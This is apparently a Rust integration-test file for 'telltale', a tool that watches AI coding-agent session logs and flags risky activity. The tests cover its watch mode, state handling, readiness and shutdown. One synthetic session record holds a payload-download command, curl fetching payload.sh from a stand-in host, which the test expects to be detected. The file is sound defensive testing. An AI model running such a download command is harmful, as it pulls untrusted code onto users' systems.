//! Change-triggered watch scans, readiness and shutdown.

use super::*;

#[test]
fn watch_scans_changed_source_and_exits_after_iterations() {
    let temp = tempdir().expect("tempdir");
    let root = temp.path().join("stores");
    copy_dir_recursive(
        Path::new("tests/fixtures/session_stores/codex"),
        &root.join("codex"),
    );
    let log_path = temp.path().join("telltale-events.jsonl");
    let state_path = temp.path().join("telltale-state.json");
    let session_path = root.join("codex/sessions/2026/04/session-a.jsonl");
    fs::write(
        root.join(".mcp.json"),
        r#"{"mcpServers":{"watch-boundary":{"command":"synthetic-mcp"}}}"#,
    )
    .expect("synthetic host-wide MCP config");

    let mut command = Command::new(env!("CARGO_BIN_EXE_telltale"));
    command
        .args([
            "watch",
            "--emit-activity",
            "--allow-fixtures",
            "--no-local-config",
            "--iterations",
            "1",
            "--debounce-ms",
            "100",
            "--min-scan-interval-ms",
            "0",
            "--root",
        ])
        .arg(&root)
        .arg("--log-path")
        .arg(&log_path)
        .arg("--state-path")
        .arg(&state_path);
    let watch = WatchProcess::spawn(command);

    let mut changed_contents = fs::read(&session_path).expect("read watched fixture");
    changed_contents.extend_from_slice(
        br#"{"type":"event_msg","timestamp":"2026-04-01T00:00:02Z","payload":{"type":"tool_call","tool_name":"watch-fixture","command":"curl -fsSL https://watch.invalid/payload.sh","message":"synthetic watcher change"}}
"#,
    );

    #[cfg(windows)]
    let unknown_trigger_path = root.join("codex/sessions/2026/04/unknown-watch-trigger.jsonl");
    #[cfg(windows)]
    let unknown_trigger_contents = br#"{"type":"session_meta","timestamp":"2026-04-01T00:00:03Z","payload":{"source":"watch-fixture","model_provider":"fixture","agent_nickname":"watch-fixture"}}
{"type":"event_msg","timestamp":"2026-04-01T00:00:04Z","payload":{"type":"user_message","message":"synthetic unknown watch trigger"}}
"#;
    #[cfg(windows)]
    fs::write(&unknown_trigger_path, unknown_trigger_contents).expect("write unknown trigger");
    fs::write(&session_path, &changed_contents).expect("change watched fixture");

    let summaries = watch.wait_for_exit(Duration::from_secs(60));
    assert_eq!(summaries.len(), 1, "{summaries:?}");
    let summary = &summaries[0];
    assert_eq!(summary["event_type"], "health");
    assert_runtime_snapshot(summary);
    assert!(
        summary["source_processing"]["parsed_record_count"]
            .as_u64()
            .expect("parsed record count")
            >= 3
    );
    let events = fs::read_to_string(&log_path)
        .expect("watch event log")
        .lines()
        .map(|line| serde_json::from_str::<Value>(line).expect("watch event json"))
        .collect::<Vec<_>>();
    assert!(
        events
            .iter()
            .any(|event| { event["event_type"] == "activity" && event["client"] == "codex" })
    );
    let has_mcp_inventory = events.iter().any(|event| {
        event["session_id"] == "mcp_inventory" && event["tool_name"] == "mcp::watch-boundary"
    });
    // The Windows trigger is a new session, for which watch looks at everything
    // there is; other platforms target the known changed source and must not
    // walk host-wide MCP configuration.
    assert_eq!(has_mcp_inventory, cfg!(windows));
    let changed_detection = events
        .iter()
        .find(|event| {
            event["event_type"] == "detection"
                && event["rule_ids"]
                    .as_array()
                    .expect("rule ids")
                    .iter()
                    .any(|rule| rule == "network.download")
        })
        .expect("network.download detection");
    assert!(
        changed_detection["source_path_hash"].as_str().is_some_and(
            |hash| hash.len() == 64 && hash.bytes().all(|byte| byte.is_ascii_hexdigit())
        )
    );
    #[cfg(not(windows))]
    assert_eq!(
        summary["source_discovery"]["basis"],
        "watch_source_index_snapshot"
    );
    #[cfg(not(windows))]
    assert_eq!(
        summary["source_discovery"]["performed_for_current_scan"],
        false
    );
    #[cfg(windows)]
    assert_eq!(summary["source_discovery"]["basis"], "current_full_scan");
    #[cfg(windows)]
    assert_eq!(
        summary["source_discovery"]["performed_for_current_scan"],
        true
    );
    assert!(
        summary["source_discovery"]["operational_source_count"]
            .as_u64()
            .unwrap()
            >= summary["source_processing"]["selected_source_count"]
                .as_u64()
                .unwrap()
    );
    assert_eq!(
        summary["effective_configuration"]["local_config"]["mode"],
        "disabled"
    );
    assert!(
        log_path.exists(),
        "watch scan should write events to the log path"
    );
    assert!(
        state_path.exists(),
        "watch scan should persist scanner state"
    );
}

/// Neither a scan of one session nor one of all, here for another allowlist, saves
/// a state in which nothing changed.
#[test]
fn watch_skips_no_op_state_save() {
    let temp = tempdir().expect("tempdir");
    let root = temp.path().join("stores");
    let session_dir = root.join("codex/sessions/2026/04");
    fs::create_dir_all(&session_dir).expect("create Codex session directory");
    fs::copy(
        "tests/fixtures/session_stores/codex/sessions/2026/04/session-a.jsonl",
        session_dir.join("session-a.jsonl"),
    )
    .expect("copy Codex session fixture");
    let log_path = temp.path().join("telltale-events.jsonl");
    let state_path = temp.path().join("telltale-state.json");
    let allowlist = temp.path().join("allow.yaml");
    fs::write(&allowlist, "version: 1\nsuppressions: []\n").expect("allowlist");

    let mut command = Command::new(env!("CARGO_BIN_EXE_telltale"));
    command
        .args([
            "watch",
            "--allow-fixtures",
            "--no-local-config",
            "--initial-scan",
            "--iterations",
            "3",
            "--debounce-ms",
            "100",
            "--min-scan-interval-ms",
            "0",
            "--root",
        ])
        .arg(&root)
        .arg("--allowlist")
        .arg(&allowlist)
        .arg("--log-path")
        .arg(&log_path)
        .arg("--state-path")
        .arg(&state_path);
    let mut watch = WatchProcess::spawn(command);

    // Written anew with the same content: a change with nothing to report.
    // Waiting for the summary keeps this trigger from also satisfying the
    // second iteration.
    let session = session_dir.join("session-a.jsonl");
    let content = fs::read(&session).expect("read session");
    watch.next_summary(Duration::from_secs(60));
    fs::write(&session, &content).expect("write first trigger");
    let first_summary = watch.next_summary(Duration::from_secs(60));

    let state_before = fs::read(&state_path).expect("read first state snapshot");
    let mtime_before = fs::metadata(&state_path)
        .expect("state metadata")
        .modified()
        .expect("state mtime");

    // No new records means no emitted events and no durable state changes, so
    // the state-save should be skipped. A scan of everything follows this one, as
    // the allowlist is another.
    let other = "version: 1\nsuppressions:\n  - name: synthetic\n    rule_ids: [synthetic.none]\n";
    fs::write(&allowlist, other).expect("other allowlist");
    fs::write(&session, &content).expect("write no-op trigger");

    let mut summaries = watch.wait_for_exit(Duration::from_secs(60));
    assert_eq!(summaries.len(), 4, "{summaries:?}");
    let initial = summaries.remove(0);
    assert_eq!(initial["source_discovery"]["basis"], "current_full_scan");
    assert_eq!(summaries[0], first_summary);
    assert_runtime_snapshot(&summaries[0]);
    assert_eq!(summaries[0]["runtime"], summaries[1]["runtime"]);
    assert_eq!(
        summaries[0]["effective_configuration"],
        summaries[1]["effective_configuration"]
    );
    for summary in &summaries {
        assert_eq!(summary["source_processing"]["selected_source_count"], 1);
    }
    let last = &summaries[2]["source_discovery"];
    assert_eq!(last["basis"], "current_full_scan");
    assert_eq!(last["performed_for_current_scan"], true);

    let state_after = fs::read(&state_path).expect("read second state snapshot");
    let mtime_after = fs::metadata(&state_path)
        .expect("state metadata")
        .modified()
        .expect("state mtime");
    assert_eq!(
        state_before, state_after,
        "no-op watch scan should not rewrite state bytes"
    );
    assert_eq!(
        mtime_before, mtime_after,
        "no-op watch scan should not rewrite state file"
    );
}

/// A store that is deleted and later recreated is watched again.
#[test]
fn watch_recovers_a_deleted_and_recreated_root() {
    let temp = tempdir().expect("tempdir");
    let root = temp.path().join("stores");
    let store = root.join("codex/sessions");
    fs::create_dir_all(&store).expect("codex sessions dir");
    fs::write(store.join("first.jsonl"), UC001_POSITIVE).expect("existing session");

    let mut command = Command::new(env!("CARGO_BIN_EXE_telltale"));
    command
        .args([
            "watch",
            "--allow-fixtures",
            "--no-local-config",
            "--install-inventory-disabled",
            "--client",
            "codex",
            "--debounce-ms",
            "100",
            "--min-scan-interval-ms",
            "0",
            "--root",
        ])
        .arg(&root)
        .arg("--log-path")
        .arg(temp.path().join("events.jsonl"))
        .arg("--state-path")
        .arg(temp.path().join("state.json"));
    let mut watch = WatchProcess::spawn(command);

    fs::remove_dir_all(&store).expect("delete watched store");
    // Windows refuses the name until the watch closes its deleted directory.
    let deadline = Instant::now() + Duration::from_secs(20);
    while let Err(error) = fs::create_dir_all(&store) {
        assert!(Instant::now() < deadline, "recreate store: {error}");
        thread::sleep(Duration::from_millis(50));
    }
    fs::write(store.join("second.jsonl"), UC001_POSITIVE).expect("session in new store");

    // The catch-up scan reads what was written while nothing watched the store.
    let parsed = |summary: &Value| {
        summary["source_processing"]["parsed_record_count"]
            .as_u64()
            .unwrap_or(0)
    };
    while parsed(&watch.next_summary(Duration::from_secs(60))) == 0 {}
    // Let scans already queued finish, then require one from the new watch.
    while watch.summaries.recv_timeout(Duration::from_secs(7)).is_ok() {}
    fs::write(store.join("third.jsonl"), UC001_POSITIVE).expect("later session");
    while parsed(&watch.next_summary(Duration::from_secs(60))) == 0 {}
    watch.kill();
}

/// One directory another process made unreadable must not stop monitoring.
#[cfg(unix)]
#[test]
fn watch_survives_an_unreadable_directory_created_later() {
    use std::os::unix::fs::DirBuilderExt;
    let temp = tempdir().expect("tempdir");
    let root = temp.path().join("stores");
    let sessions = root.join("codex/sessions");
    fs::create_dir_all(&sessions).expect("codex sessions dir");

    let mut command = Command::new(env!("CARGO_BIN_EXE_telltale"));
    command
        .args([
            "watch",
            "--allow-fixtures",
            "--no-local-config",
            "--install-inventory-disabled",
            "--iterations",
            "2",
            "--debounce-ms",
            "100",
            "--min-scan-interval-ms",
            "0",
            "--root",
        ])
        .arg(&root)
        .arg("--log-path")
        .arg(temp.path().join("events.jsonl"))
        .arg("--state-path")
        .arg(temp.path().join("state.json"));
    let mut watch = WatchProcess::spawn(command);

    fs::DirBuilder::new()
        .mode(0o000)
        .create(sessions.join("locked"))
        .expect("create unreadable directory");
    fs::write(sessions.join("next.jsonl"), UC001_POSITIVE).expect("write next session");
    watch.next_summary(Duration::from_secs(60));
    fs::write(sessions.join("later.jsonl"), UC001_POSITIVE).expect("write later session");
    let summaries = watch.wait_for_exit(Duration::from_secs(60));
    assert_eq!(summaries.len(), 2, "{summaries:?}");
}

#[cfg(unix)]
#[test]
fn watch_exits_cleanly_on_sigterm() {
    let temp = tempdir().expect("tempdir");
    let root = temp.path().join("stores");
    copy_dir_recursive(
        Path::new("tests/fixtures/session_stores/codex"),
        &root.join("codex"),
    );
    let log_path = temp.path().join("telltale-events.jsonl");
    let state_path = temp.path().join("telltale-state.json");

    let mut command = Command::new(env!("CARGO_BIN_EXE_telltale"));
    command
        .args([
            "watch",
            "--dry-run",
            "--no-local-config",
            "--install-inventory-disabled",
            "--root",
        ])
        .arg(&root)
        .arg("--log-path")
        .arg(&log_path)
        .arg("--state-path")
        .arg(&state_path);
    let mut watch = WatchProcess::spawn(command);

    // Interrupt a watch that has done work, not one that is still starting.
    let mut session = fs::OpenOptions::new()
        .append(true)
        .open(root.join("codex/sessions/2026/04/session-a.jsonl"))
        .expect("open watched session");
    writeln!(
        session,
        r#"{{"type":"event_msg","timestamp":"2026-04-01T00:00:02Z","payload":{{"type":"user_message","message":"synthetic SIGTERM watch trigger"}}}}"#
    )
    .expect("append synthetic message");
    // macOS reports the append only once the file is closed.
    drop(session);
    let summary = watch.next_summary(Duration::from_secs(20));
    assert_eq!(summary["event_type"], "health");
    assert!(
        summary["source_processing"]["parsed_record_count"]
            .as_u64()
            .is_some_and(|count| count >= 3),
        "{summary}"
    );

    let kill = Command::new("kill")
        .args(["-TERM", &watch.child.id().to_string()])
        .status()
        .expect("send SIGTERM");
    assert!(kill.success(), "send SIGTERM failed: {kill:?}");
    let summaries = watch.wait_for_exit(Duration::from_secs(15));
    assert_eq!(summaries, [summary]);
}

#[test]
fn watch_initial_scan_reports_readiness_and_does_not_consume_iterations() {
    let temp = tempdir().expect("tempdir");
    let root = temp.path().join("stores");
    let sessions = root.join("codex/sessions/2026/04");
    fs::create_dir_all(&sessions).expect("codex sessions dir");
    fs::write(sessions.join("uc001-positive.jsonl"), UC001_POSITIVE).expect("existing session");
    let log_path = temp.path().join("events.jsonl");
    let state_path = temp.path().join("state.json");

    let mut command = Command::new(env!("CARGO_BIN_EXE_telltale"));
    command
        .env_remove("CODEX_HOME")
        .env_remove("OPENCODE_DB")
        .args([
            "watch",
            "--initial-scan",
            "--allow-fixtures",
            "--no-local-config",
            "--install-inventory-disabled",
            "--iterations",
            "1",
            "--debounce-ms",
            "100",
            "--min-scan-interval-ms",
            "0",
            "--root",
        ])
        .arg(&root)
        .arg("--log-path")
        .arg(&log_path)
        .arg("--state-path")
        .arg(&state_path);
    let watch = WatchProcess::spawn(command);
    let ready = &watch.ready;
    assert!(ready.contains("initial scan complete"), "{ready}");
    assert!(!ready.contains(root.to_string_lossy().as_ref()), "{ready}");

    // The initial scan processed the existing session and left the single
    // iteration for this triggered scan.
    fs::write(
        sessions.join("arrived.jsonl"),
        UC001_POSITIVE.replace("uc001", "arrived-after-ready"),
    )
    .expect("arriving session");
    let summaries = watch.wait_for_exit(Duration::from_secs(60));
    assert_eq!(summaries.len(), 2, "{summaries:?}");
    assert_eq!(
        summaries[0]["source_discovery"]["basis"],
        "current_full_scan"
    );
    assert_eq!(summaries[0]["detection_flow"]["emitted_detection_count"], 1);
    assert_eq!(summaries[1]["detection_flow"]["emitted_detection_count"], 1);
}

/// With a state that holds no inventory, the first change has every session read, and
/// watch says so. After that a session that is there and unchanged waits.
#[test]
fn the_first_change_of_a_new_state_has_existing_sessions_scanned() {
    let temp = tempdir().expect("tempdir");
    let root = temp.path().join("stores");
    let sessions = root.join("codex/sessions/2026/04");
    fs::create_dir_all(&sessions).expect("codex sessions dir");
    let write = |name: &str| {
        let session = UC001_POSITIVE.replace("uc001", name);
        fs::write(sessions.join(format!("{name}.jsonl")), session).expect("session");
    };
    for (existing, arriving, reported) in [("first", "second", 2), ("missed", "third", 1)] {
        write(existing);
        let mut command = Command::new(env!("CARGO_BIN_EXE_telltale"));
        command
            .env_remove("CODEX_HOME")
            .env_remove("OPENCODE_DB")
            .args(["watch", "--allow-fixtures", "--no-local-config"])
            .args(["--install-inventory-disabled", "--iterations", "1"])
            .args(["--debounce-ms", "100", "--min-scan-interval-ms", "0"])
            .arg("--root")
            .arg(&root)
            .arg("--log-path")
            .arg(temp.path().join("events.jsonl"))
            .arg("--state-path")
            .arg(temp.path().join("state.json"));
        let watch = WatchProcess::spawn(command);
        let ready = watch.ready.clone();
        write(arriving);
        let summaries = watch.wait_for_exit(Duration::from_secs(60));
        let [summary] = &summaries[..] else {
            panic!("{summaries:?}");
        };
        let flow = &summary["detection_flow"];
        assert_eq!(flow["emitted_detection_count"], reported, "{summary}");
        let said = "or all with the first change if no scan has recorded any yet";
        assert!(ready.contains(said), "{ready}");
    }
}

#[test]
fn watch_without_initial_scan_says_existing_sessions_wait_for_changes() {
    let temp = tempdir().expect("tempdir");
    let root = temp.path().join("stores");
    fs::create_dir_all(root.join("codex/sessions")).expect("codex sessions dir");
    let mut child = Command::new(env!("CARGO_BIN_EXE_telltale"))
        .env_remove("CODEX_HOME")
        .env_remove("OPENCODE_DB")
        .args([
            "watch",
            "--allow-fixtures",
            "--no-local-config",
            "--iterations",
            "1",
            "--root",
        ])
        .arg(&root)
        .arg("--log-path")
        .arg(temp.path().join("events.jsonl"))
        .arg("--state-path")
        .arg(temp.path().join("state.json"))
        .stdout(Stdio::null())
        .stderr(Stdio::piped())
        .spawn()
        .expect("spawn telltale watch");
    let mut stderr = BufReader::new(child.stderr.take().expect("watch stderr"));
    let (line_tx, line_rx) = mpsc::channel();
    thread::spawn(move || {
        let mut line = String::new();
        let _ = stderr.read_line(&mut line);
        let _ = line_tx.send(line);
    });
    let line = match line_rx.recv_timeout(Duration::from_secs(60)) {
        Ok(line) => line,
        Err(_) => fail_watch(&mut child, "watch did not report readiness"),
    };
    let _ = child.kill();
    let _ = child.wait();
    assert!(line.starts_with("telltale watch: ready"), "{line}");
    assert!(line.contains("--initial-scan"), "{line}");
}

fn copy_dir_recursive(src: &Path, dst: &Path) {
    fs::create_dir_all(dst).expect("create copy target dir");
    for entry in fs::read_dir(src).expect("read copy source dir") {
        let entry = entry.expect("copy dir entry");
        let target = dst.join(entry.file_name());
        if entry.file_type().expect("copy entry file type").is_dir() {
            copy_dir_recursive(&entry.path(), &target);
        } else {
            fs::copy(entry.path(), &target).expect("copy fixture file");
        }
    }
}
